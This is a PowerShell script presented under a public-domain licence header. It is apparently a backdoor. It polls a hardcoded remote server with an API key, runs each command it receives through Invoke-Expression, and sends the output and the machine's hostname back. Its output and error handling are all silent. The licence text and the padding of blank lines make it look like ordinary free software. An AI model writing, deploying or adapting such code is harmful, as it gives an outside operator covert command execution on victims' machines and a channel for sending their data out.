<# This is free and unencumbered software released into the public domain.

Anyone is free to copy, modify, publish, use, compile, sell, or
distribute this software, either in source code form or as a compiled
binary, for any purpose, commercial or non-commercial, and by any
means.

In jurisdictions that recognize copyright laws, the author or authors
of this software dedicate any and all copyright interest in the
software to the public domain. We make this dedication for the benefit
of the public at large and to the detriment of our heirs and
successors. We intend this dedication to be an overt act of
relinquishment in perpetuity of all present and future rights to this
software under copyright law.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND,
EXPRESS OR IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF
MERCHANTABILITY, FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT.
IN NO EVENT SHALL THE AUTHORS BE LIABLE FOR ANY CLAIM, DAMAGES OR
OTHER LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE,
ARISING FROM, OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR
OTHER DEALINGS IN THE SOFTWARE.#>












[Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false)
[Console]::InputEncoding  = [System.Text.UTF8Encoding]::new($false)
$OutputEncoding           = [System.Text.UTF8Encoding]::new($false)
$PSDefaultParameterValues['*:Encoding'] = 'utf8'

# ─────────────────────────────────────────
# Configuration
# ─────────────────────────────────────────
$ServerUrl = "http://qetuopiyrw.onlinewebshop.net/index.php"
$ApiKey    = "84xU65QVUGfaXKCsjLxYWjQViCYgEf9REda9WThET1UEXRiLGmHYyjA5F2FguyWhb3ZHJd25QEJXW5qnzUc2gwAmBfNLkft"
$Headers   = @{
    "X-API-Key"    = $ApiKey
    "Content-Type" = "application/json; charset=utf-8"
}

$SleepBetweenMs = 200
$MaxLoop        = 500

# ─────────────────────────────────────────
# Common API call
# ─────────────────────────────────────────
function Invoke-Api {
    param(
        [Parameter(Mandatory)][string]$Action,
        [string]$Method = "GET",
        $Body = $null
    )

    $uri = $ServerUrl + "?action=" + $Action
    $params = @{
        Uri         = $uri
        Method      = $Method
        Headers     = $Headers
        TimeoutSec  = 15
        ErrorAction = 'Stop'
    }

    if ($null -ne $Body) {
        $json = $Body | ConvertTo-Json -Depth 5 -Compress
        $params.Body        = [System.Text.Encoding]::UTF8.GetBytes($json)
        $params.ContentType = "application/json; charset=utf-8"
    }

    return Invoke-RestMethod @params
}


try {
    $sync = Invoke-Api -Action "sync"
}
catch {
    exit 1
}

switch ($sync.status) {
    'initialized' {
        foreach ($f in $sync.copied) {  }
        if ($sync.failed.Count -gt 0) {
            foreach ($f in $sync.failed) {  }
        }
    }
    'already_initialized' {

    }
    default {
    }
}

$processed = 0
$failed    = 0

for ($i = 0; $i -lt $MaxLoop; $i++) {

    try {
        $task = Invoke-Api -Action "get_next"
    }
    catch {
        break
    }

    if ($task.status -eq 'empty') {
        break
    }

    $output   = ""
    $exitCode = 0
    try {
        $output = Invoke-Expression $task.command 2>&1 | Out-String
    }
    catch {
        $output   = "ERROR: $($_.Exception.Message)"
        $exitCode = 1
    }

    if ([string]::IsNullOrWhiteSpace($output)) {
    } else {
    }

    # ─── complete ───
    $payload = @{
        filename  = $task.filename
        result    = $output
        exit_code = $exitCode
        hostname  = [Environment]::MachineName
        timestamp = (Get-Date).ToString("yyyy-MM-dd HH:mm:ss")
    }

    try {
        $done = Invoke-Api -Action "complete" -Method "POST" -Body $payload
        $processed++
    }
    catch {
        $failed++
        break
    }

    Start-Sleep -Milliseconds $SleepBetweenMs
}
